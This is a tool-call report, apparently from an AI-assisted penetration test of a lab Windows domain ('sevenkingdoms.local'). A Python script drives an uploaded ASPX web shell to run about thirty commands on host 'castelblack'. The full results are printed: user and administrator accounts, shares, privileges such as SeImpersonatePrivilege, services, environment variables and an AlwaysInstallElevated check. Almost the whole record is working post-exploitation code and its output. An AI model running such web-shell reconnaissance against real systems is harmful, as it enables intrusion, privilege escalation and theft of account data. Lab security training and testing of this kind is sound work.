# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-6
- **Identifier**: webshell_rce_validate_castelbl
- **Call ID**: 3Fvv5SYvJtlW70PNmU8OXXrQlNl

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |
    python3 -c "
    import http.client, urllib.parse, base64, os, subprocess
    os.environ['OPENSSL_CONF'] = '/dev/null'

    H = '192.168.56.22'
    PORT = 80

    # 1) cmd.aspx?c= 多命令 RCE 验证
    print('=== cmd.aspx?c= RCE 多命令验证 ===')
    rce_cmds = [
        'whoami',
        'hostname',
        'ipconfig',
        'whoami /all',
        'ipconfig /all',
        'net user',
        'net localgroup administrators',
        'net view',
        'net share',
        'net localgroup',
        'systeminfo',
        'tasklist',
        'tasklist /v',
        'qwinsta',
        'query user',
        'set',
        'echo PWNED-CASTELBLACK-RCE-OK > C:\\Windows\\Temp\\rce_test.txt && dir C:\\Windows\\Temp\\rce_test.txt',
        'type C:\\Windows\\Temp\\rce_test.txt',
        'powershell -c \"whoami\"',
        'powershell -c \"Get-Process | Select-Object -First 5\"',
        'reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v AlwaysInstallElevated 2>&1',
        'reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v AlwaysInstallElevated 2>&1',
        'whoami /priv',
        'sc query',
        'wmic service list brief',
        'net user Administrator 2>&1',
        'net accounts',
        'net config workstation',
        'net config server',
    ]
    for cmd in rce_cmds:
        try:
            c = http.client.HTTPConnection(H, PORT, timeout=8)
            encoded_cmd = urllib.parse.quote(cmd)
            path = f'/upload/cmd.aspx?c={encoded_cmd}'
            c.request('GET', path, headers={'Host': H})
            r = c.getresponse()
            out = r.read(3000)
            print(f'\\n--- CMD: {cmd[:60]!r} ---')
            print(f'status={r.status}')
            print(f'body={out[:1500]!r}')
            c.close()
        except Exception as e:
            print(f'\\n--- CMD: {cmd[:60]!r} ERR: {e} ---')
    "
shell: ""
timeout: 90
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 90 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_3398726461.sh
[info] Stdout(stream):
=== cmd.aspx?c= RCE 多命令验证 ===

--- CMD: 'whoami' ---
status=200
body=b'OUT:iis apppool\\defaultapppool\r\n\nERR:'

--- CMD: 'hostname' ---
status=200
body=b'OUT:castelblack\r\n\nERR:'

--- CMD: 'ipconfig' ---
status=200
body=b'OUT:\r\nWindows IP Configuration\r\n\r\n\r\nEthernet adapter Ethernet 2:\r\n\r\n   Connection-specific DNS Suffix  . : \r\n   Link-local IPv6 Address . . . . . : fe80::a94c:f991:4401:eeee%4\r\n   IPv4 Address. . . . . . . . . . . : 192.168.56.22\r\n   Subnet Mask . . . . . . . . . . . : 255.255.255.0\r\n   Default Gateway . . . . . . . . . : \r\n\r\nEthernet adapter Ethernet:\r\n\r\n   Connection-specific DNS Suffix  . : \r\n   Link-local IPv6 Address . . . . . : fe80::8b6:eebd:cf8e:5ff%5\r\n   IPv4 Address. . . . . . . . . . . : 10.0.2.15\r\n   Subnet Mask . . . . . . . . . . . : 255.255.255.0\r\n   Default Gateway . . . . . . . . . : 10.0.2.2\r\n\nERR:'

--- CMD: 'whoami /all' ---
status=200
body=b'OUT:\r\nUSER INFORMATION\r\n----------------\r\n\r\nUser Name                  SID                                                          \r\n========================== =============================================================\r\niis apppool\\defaultapppool S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415\r\n\r\n\r\nGROUP INFORMATION\r\n-----------------\r\n\r\nGroup Name                           Type             SID          Attributes                                        \r\n==================================== ================ ============ ==================================================\r\nMandatory Label\\High Mandatory Level Label            S-1-16-12288                                                   \r\nEveryone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group\r\nBUILTIN\\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group\r\nNT AUTHORITY\\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group\r\nCONSOLE LOGON                        Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group\r\nNT AUTHORITY\\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group\r\nNT AUTHORITY\\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group\r\nBUILTIN\\IIS_IUSRS                    Alias            S-1-5-32-568 Mand'

--- CMD: 'ipconfig /all' ---
status=200
body=b'OUT:\r\nWindows IP Configuration\r\n\r\n   Host Name . . . . . . . . . . . . : castelblack\r\n   Primary Dns Suffix  . . . . . . . : north.sevenkingdoms.local\r\n   Node Type . . . . . . . . . . . . : Hybrid\r\n   IP Routing Enabled. . . . . . . . : No\r\n   WINS Proxy Enabled. . . . . . . . : No\r\n   DNS Suffix Search List. . . . . . : north.sevenkingdoms.local\r\n                                       sevenkingdoms.local\r\n\r\nEthernet adapter Ethernet 2:\r\n\r\n   Connection-specific DNS Suffix  . : \r\n   Description . . . . . . . . . . . : Intel(R) PRO/1000 MT Desktop Adapter #2\r\n   Physical Address. . . . . . . . . : 08-00-27-E2-3E-A6\r\n   DHCP Enabled. . . . . . . . . . . : No\r\n   Autoconfiguration Enabled . . . . : Yes\r\n   Link-local IPv6 Address . . . . . : fe80::a94c:f991:4401:eeee%4(Preferred) \r\n   IPv4 Address. . . . . . . . . . . : 192.168.56.22(Preferred) \r\n   Subnet Mask . . . . . . . . . . . : 255.255.255.0\r\n   Default Gateway . . . . . . . . . : \r\n   DHCPv6 IAID . . . . . . . . . . . : 117964839\r\n   DHCPv6 Client DUID. . . . . . . . : 00-01-00-01-31-BF-D8-B3-08-00-27-7A-A2-FC\r\n   DNS Servers . . . . . . . . . . . : 192.168.56.11\r\n   NetBIOS over Tcpip. . . . . . . . : Enabled\r\n\r\nEthernet adapter Ethernet:\r\n\r\n   Connection-specific DNS Suffix  . : \r\n   Description . . . . . . . . . . . : Intel(R) PRO/1000 MT Desktop Adapter\r\n   Physical Address. . . . . . . . . : 08-00-27-7A-A2-FC\r\n   DHCP Enabled. . . . . . . . . . . : Yes\r\n   Autoconfiguration Enabled . . . . : Yes\r\n   Link-local IPv6'

--- CMD: 'net user' ---
status=200
body=b'OUT:\r\nUser accounts for \\\\CASTELBLACK\r\n\r\n-------------------------------------------------------------------------------\r\nAdministrator            DefaultAccount           Guest                    \r\nvagrant                  WDAGUtilityAccount       \r\nThe command completed successfully.\r\n\r\n\nERR:'

--- CMD: 'net localgroup administrators' ---
status=200
body=b'OUT:Alias name     administrators\r\nComment        Administrators have complete and unrestricted access to the computer/domain\r\n\r\nMembers\r\n\r\n-------------------------------------------------------------------------------\r\nAdministrator\r\nNORTH\\Domain Admins\r\nNORTH\\jeor.mormont\r\nvagrant\r\nThe command completed successfully.\r\n\r\n\nERR:'

--- CMD: 'net view' ERR: timed out ---

--- CMD: 'net share' ---
status=200
body=b'OUT:\r\nShare name   Resource                        Remark\r\n\r\n-------------------------------------------------------------------------------\r\nIPC$                                         Remote IPC                        \r\nC$           C:\\                             Default share                     \r\nADMIN$       C:\\Windows                      Remote Admin                      \r\nall          C:\\shares\\all                   Basic RW share for all            \r\npublic       C:\\shares\\public                Basic Read share for all domain...\r\nThe command completed successfully.\r\n\r\n\nERR:'

--- CMD: 'net localgroup' ---
status=200
body=b'OUT:\r\nAliases for \\\\CASTELBLACK\r\n\r\n-------------------------------------------------------------------------------\r\n*Access Control Assistance Operators\r\n*Administrators\r\n*Backup Operators\r\n*Certificate Service DCOM Access\r\n*Cryptographic Operators\r\n*Device Owners\r\n*Distributed COM Users\r\n*Event Log Readers\r\n*Guests\r\n*Hyper-V Administrators\r\n*IIS_IUSRS\r\n*Network Configuration Operators\r\n*Performance Log Users\r\n*Performance Monitor Users\r\n*Power Users\r\n*Print Operators\r\n*RDS Endpoint Servers\r\n*RDS Management Servers\r\n*RDS Remote Access Servers\r\n*Remote Desktop Users\r\n*Remote Management Users\r\n*Replicator\r\n*SQLServer2005SQLBrowserUser$CASTELBLACK\r\n*Storage Replica Administrators\r\n*System Managed Accounts Group\r\n*Users\r\nThe command completed successfully.\r\n\r\n\nERR:'

--- CMD: 'systeminfo' ---
status=200
body=b'OUT:\r\nHost Name:                 CASTELBLACK\r\nOS Name:                   Microsoft Windows Server 2019 Datacenter Evaluation\r\nOS Version:                10.0.17763 N/A Build 17763\r\nOS Manufacturer:           Microsoft Corporation\r\nOS Configuration:          Member Server\r\nOS Build Type:             Multiprocessor Free\r\nRegistered Owner:          \r\nRegistered Organization:   Vagrant\r\nProduct ID:                00431-20000-00000-AA342\r\nOriginal Install Date:     6/13/2026, 8:31:54 PM\r\nSystem Boot Time:          6/22/2026, 3:02:31 AM\r\nSystem Manufacturer:       innotek GmbH\r\nSystem Model:              VirtualBox\r\nSystem Type:               x64-based PC\r\nProcessor(s):              1 Processor(s) Installed.\r\n                           [01]: Intel64 Family 6 Model 85 Stepping 7 GenuineIntel ~2095 Mhz\r\nBIOS Version:              innotek GmbH VirtualBox, 12/1/2006\r\nWindows Directory:         C:\\Windows\r\nSystem Directory:          C:\\Windows\\system32\r\nBoot Device:               \\Device\\HarddiskVolume1\r\nSystem Locale:             en-us;English (United States)\r\nInput Locale:              en-us;English (United States)\r\nTime Zone:                 (UTC-08:00) Pacific Time (US & Canada)\r\nTotal Physical Memory:     6,000 MB\r\nAvailable Physical Memory: 3,678 MB\r\nVirtual Memory: Max Size:  7,664 MB\r\nVirtual Memory: Available: 5,339 MB\r\nVirtual Memory: In Use:    2,325 MB\r\nPage File Location(s):     C:\\pagefile.sys\r\nDomain:                    north.sevenkingdoms.local\r\nLogon Server:            '

--- CMD: 'tasklist' ---
status=200

[info] Stdout(stream):
body=b'OUT:\r\nImage Name                     PID Session Name        Session#    Mem Usage\r\n========================= ======== ================ =========== ============\r\nSystem Idle Process              0                            0          8 K\r\nSystem                           4                            0        152 K\r\nRegistry                        88                            0     93,920 K\r\nsmss.exe                       304                            0      1,084 K\r\ncsrss.exe                      392                            0      5,432 K\r\nwininit.exe                    468                            0      6,668 K\r\ncsrss.exe                      476                            1      4,608 K\r\nwinlogon.exe                   532                            1     10,320 K\r\nservices.exe                   620                            0     14,048 K\r\nlsass.exe                      628                            0     22,432 K\r\nsvchost.exe                    748                            0      3,800 K\r\nsvchost.exe                    768                            0     23,984 K\r\nfontdrvhost.exe                788                            1      4,228 K\r\nfontdrvhost.exe                796                            0      4,264 K\r\nsvchost.exe                    872                            0     12,904 K\r\nsvchost.exe                    924                            0      9,644 K\r\nLogonUI.exe                    988                            1     42,372 K\r\ndwm.exe     '

--- CMD: 'tasklist /v' ---
status=200
body=b'OUT:\r\nImage Name                     PID Session Name        Session#    Mem Usage Status          User Name                                              CPU Time Window Title                                                            \r\n========================= ======== ================ =========== ============ =============== ================================================== ============ ========================================================================\r\nSystem Idle Process              0                            0          8 K Unknown         NT AUTHORITY\\SYSTEM                                   466:33:45 N/A                                                                     \r\nSystem                           4                            0        152 K Unknown         N/A                                                     0:20:02 N/A                                                                     \r\nRegistry                        88                            0     93,920 K Unknown         N/A                                                     0:00:30 N/A                                                                     \r\nsmss.exe                       304                            0      1,084 K Unknown         N/A                                                     0:00:00 N/A                                                                     \r\ncsrss.exe                      392                            0      5,432 K Unknown         N/A            '

--- CMD: 'qwinsta' ---
status=200
body=b'OUT:\nERR:No session exists for *\r\n'

--- CMD: 'query user' ---
status=200
body=b'OUT:\nERR:No User exists for *\r\n'

--- CMD: 'set' ---
status=200
body=b'OUT:ALLUSERSPROFILE=C:\\ProgramData\r\nAPPDATA=C:\\Windows\\system32\\config\\systemprofile\\AppData\\Roaming\r\nAPP_POOL_CONFIG=C:\\inetpub\\temp\\apppools\\DefaultAppPool\\DefaultAppPool.config\r\nAPP_POOL_ID=DefaultAppPool\r\nCommonProgramFiles=C:\\Program Files\\Common Files\r\nCommonProgramFiles(x86)=C:\\Program Files (x86)\\Common Files\r\nCommonProgramW6432=C:\\Program Files\\Common Files\r\nCOMPUTERNAME=CASTELBLACK\r\nComSpec=C:\\Windows\\system32\\cmd.exe\r\nDriverData=C:\\Windows\\System32\\Drivers\\DriverData\r\nLOCALAPPDATA=C:\\Windows\\system32\\config\\systemprofile\\AppData\\Local\r\nNUMBER_OF_PROCESSORS=2\r\nOS=Windows_NT\r\nPath=C:\\Windows\\system32;C:\\Windows;C:\\Windows\\System32\\Wbem;C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\;C:\\Windows\\System32\\OpenSSH\\;c:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn\\;c:\\Program Files (x86)\\Microsoft SQL Server\\150\\Tools\\Binn\\;c:\\Program Files\\Microsoft SQL Server\\150\\Tools\\Binn\\;c:\\Program Files\\Microsoft SQL Server\\150\\DTS\\Binn\\;C:\\Program Files (x86)\\Microsoft SQL Server\\160\\DTS\\Binn\\;C:\\Windows\\system32\\config\\systemprofile\\AppData\\Local\\Microsoft\\WindowsApps\r\nPATHEXT=.COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC\r\nPROCESSOR_ARCHITECTURE=AMD64\r\nPROCESSOR_IDENTIFIER=Intel64 Family 6 Model 85 Stepping 7, GenuineIntel\r\nPROCESSOR_LEVEL=6\r\nPROCESSOR_REVISION=5507\r\nProgramData=C:\\ProgramData\r\nProgramFiles=C:\\Program Files\r\nProgramFiles(x86)=C:\\Program Files (x86)\r\nProgramW6432=C:\\Program Files\r\nPROMPT=$P$G\r\nPSModulePath=C:\\Program Files\\WindowsPowerShell'

--- CMD: 'echo PWNED-CASTELBLACK-RCE-OK > C:\\Windows\\Temp\rce_test.txt ' ---
status=200
body=b'OUT:\nERR:Access is denied.\r\n'

--- CMD: 'type C:\\Windows\\Temp\rce_test.txt' ---
status=200
body=b'OUT:\nERR:The system cannot find the file specified.\r\n'

--- CMD: 'powershell -c "whoami"' ---
status=200
body=b'OUT:iis apppool\\defaultapppool\r\n\nERR:'

--- CMD: 'powershell -c "Get-Process | Select-Object -First 5"' ---
status=200
body=b'OUT:\r\nHandles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName                                                  \r\n-------  ------    -----      -----     ------     --  -- -----------                                                  \r\n     77       5     4296       3824       0.03   4912   0 cmd                                                          \r\n     77       5     4300       3824       0.06   6808   0 cmd                                                          \r\n    124       8     6480      10752       0.02   1120   0 conhost                                                      \r\n    124       8     6480      10732       0.05   3732   0 conhost                                                      \r\n    542      20     2260       5432               392   0 csrss                                                        \r\n\r\n\r\n\nERR:'

--- CMD: 'reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Pol' ---
status=200
body=b'OUT:\r\n\r\nERROR: The system was unable to find the specified registry key or value.\r\n\nERR:'

--- CMD: 'reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Pol' ---
status=200
body=b'OUT:ERROR: The system was unable to find the specified registry key or value.\r\n\nERR:'

--- CMD: 'whoami /priv' ---
status=200
body=b'OUT:\r\nPRIVILEGES INFORMATION\r\n----------------------\r\n\r\nPrivilege Name                Description                               State   \r\n============================= ========================================= ========\r\nSeAssignPrimaryTokenPrivilege Replace a process level token             Disabled\r\nSeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled\r\nSeAuditPrivilege              Generate security audits                  Disabled\r\nSeChangeNotifyPrivilege       Bypass traverse checking                  Enabled \r\nSeImpersonatePrivilege        Impersonate a client after authentication Enabled \r\nSeCreateGlobalPrivilege       Create global objects                     Enabled \r\nSeIncreaseWorkingSetPrivilege Increase a process working set            Disabled\r\n\nERR:'

--- CMD: 'sc query' ---
status=200

[info] Stdout(stream):
body=b'OUT:\r\nSERVICE_NAME: AppHostSvc\r\nDISPLAY_NAME: Application Host Helper Service\r\n        TYPE               : 30  WIN32  \r\n        STATE              : 4  RUNNING \r\n                                (STOPPABLE, PAUSABLE, ACCEPTS_SHUTDOWN)\r\n        WIN32_EXIT_CODE    : 0  (0x0)\r\n        SERVICE_EXIT_CODE  : 0  (0x0)\r\n        CHECKPOINT         : 0x0\r\n        WAIT_HINT          : 0x0\r\n\r\nSERVICE_NAME: AzureAttestService\r\nDISPLAY_NAME: AzureAttestService\r\n        TYPE               : 30  WIN32  \r\n        STATE              : 4  RUNNING \r\n                                (STOPPABLE, NOT_PAUSABLE, ACCEPTS_PRESHUTDOWN)\r\n        WIN32_EXIT_CODE    : 0  (0x0)\r\n        SERVICE_EXIT_CODE  : 0  (0x0)\r\n        CHECKPOINT         : 0x0\r\n        WAIT_HINT          : 0x0\r\n\r\nSERVICE_NAME: BFE\r\nDISPLAY_NAME: Base Filtering Engine\r\n        TYPE               : 20  WIN32_SHARE_PROCESS  \r\n        STATE              : 4  RUNNING \r\n                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)\r\n        WIN32_EXIT_CODE    : 0  (0x0)\r\n        SERVICE_EXIT_CODE  : 0  (0x0)\r\n        CHECKPOINT         : 0x0\r\n        WAIT_HINT          : 0x0\r\n\r\nSERVICE_NAME: BrokerInfrastructure\r\nDISPLAY_NAME: Background Tasks Infrastructure Service\r\n        TYPE               : 20  WIN32_SHARE_PROCESS  \r\n        STATE              : 4  RUNNING \r\n                                (NOT_STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)\r\n        WIN32_EXIT_CODE    : 0  (0x0)\r\n        SERVICE_EXIT_CODE  : 0  (0x0)\r\n        C'

--- CMD: 'wmic service list brief' ---
status=200
body=b'OUT:ExitCode  Name                                      ProcessId  StartMode  State    Status   \r\r\n1077      AJRouter                                  0          Manual     Stopped  OK       \r\r\n1077      ALG                                       0          Manual     Stopped  OK       \r\r\n0         AppHostSvc                                2768       Auto       Running  OK       \r\r\n1077      AppIDSvc                                  0          Manual     Stopped  OK       \r\r\n1077      Appinfo                                   0          Manual     Stopped  OK       \r\r\n1077      AppMgmt                                   0          Manual     Stopped  OK       \r\r\n0         AppReadiness                              0          Manual     Stopped  OK       \r\r\n1077      AppVClient                                0          Disabled   Stopped  OK       \r\r\n0         AppXSvc                                   0          Manual     Stopped  OK       \r\r\n1077      aspnet_state                              0          Manual     Stopped  OK       \r\r\n1077      AudioEndpointBuilder                      0          Manual     Stopped  OK       \r\r\n1077      Audiosrv                                  0          Manual     Stopped  OK       \r\r\n1077      AxInstSV                                  0          Manual     Stopped  OK       \r\r\n0         AzureAttestService                        2784       Auto       Running  OK       \r\r\n0         BFE                                       1452       Auto    '

--- CMD: 'net user Administrator 2>&1' ---
status=200
body=b"OUT:User name                    Administrator\r\nFull Name                    \r\nComment                      Built-in account for administering the computer/domain\r\nUser's comment               \r\nCountry/region code          000 (System Default)\r\nAccount active               Yes\r\nAccount expires              Never\r\n\r\nPassword last set            6/13/2026 8:55:41 PM\r\nPassword expires             Never\r\nPassword changeable          6/14/2026 8:55:41 PM\r\nPassword required            Yes\r\nUser may change password     Yes\r\n\r\nWorkstations allowed         All\r\nLogon script                 \r\nUser profile                 \r\nHome directory               \r\nLast logon                   Never\r\n\r\nLogon hours allowed          All\r\n\r\nLocal Group Memberships      *Administrators       \r\nGlobal Group memberships     *None                 \r\nThe command completed successfully.\r\n\r\n\nERR:"

--- CMD: 'net accounts' ---
status=200
body=b'OUT:Force user logoff how long after time expires?:       Never\r\nMinimum password age (days):                          1\r\nMaximum password age (days):                          37201\r\nMinimum password length:                              5\r\nLength of password history maintained:                24\r\nLockout threshold:                                    5\r\nLockout duration (minutes):                           5\r\nLockout observation window (minutes):                 5\r\nComputer role:                                        SERVER\r\nThe command completed successfully.\r\n\r\n\nERR:'

--- CMD: 'net config workstation' ---
status=200
body=b'OUT:Computer name                        \\\\CASTELBLACK\r\nFull Computer name                   castelblack.north.sevenkingdoms.local\r\nUser name                            CASTELBLACK$\r\n\r\nWorkstation active on                \r\n\tNetBT_Tcpip_{40BB8763-6D45-46BD-9F83-3A75F16E3489} (080027E23EA6)\r\n\tNetBT_Tcpip_{56B20D67-7A8E-40EE-85A2-C800FB6505C4} (0800277AA2FC)\r\n\r\nSoftware version                     Windows Server 2019 Datacenter Evaluation\r\n\r\nWorkstation domain                   NORTH\r\nWorkstation Domain DNS Name          north.sevenkingdoms.local\r\nLogon domain                         NORTH\r\n\r\nCOM Open Timeout (sec)               0\r\nCOM Send Count (byte)                16\r\nCOM Send Timeout (msec)              250\r\nThe command completed successfully.\r\n\r\n\nERR:'

--- CMD: 'net config server' ---
status=200
body=b'OUT:\nERR:System error 5 has occurred.\r\n\r\nAccess is denied.\r\n\r\n'

[info] Execution completed in 18s
``````````

## STDERR

(empty)
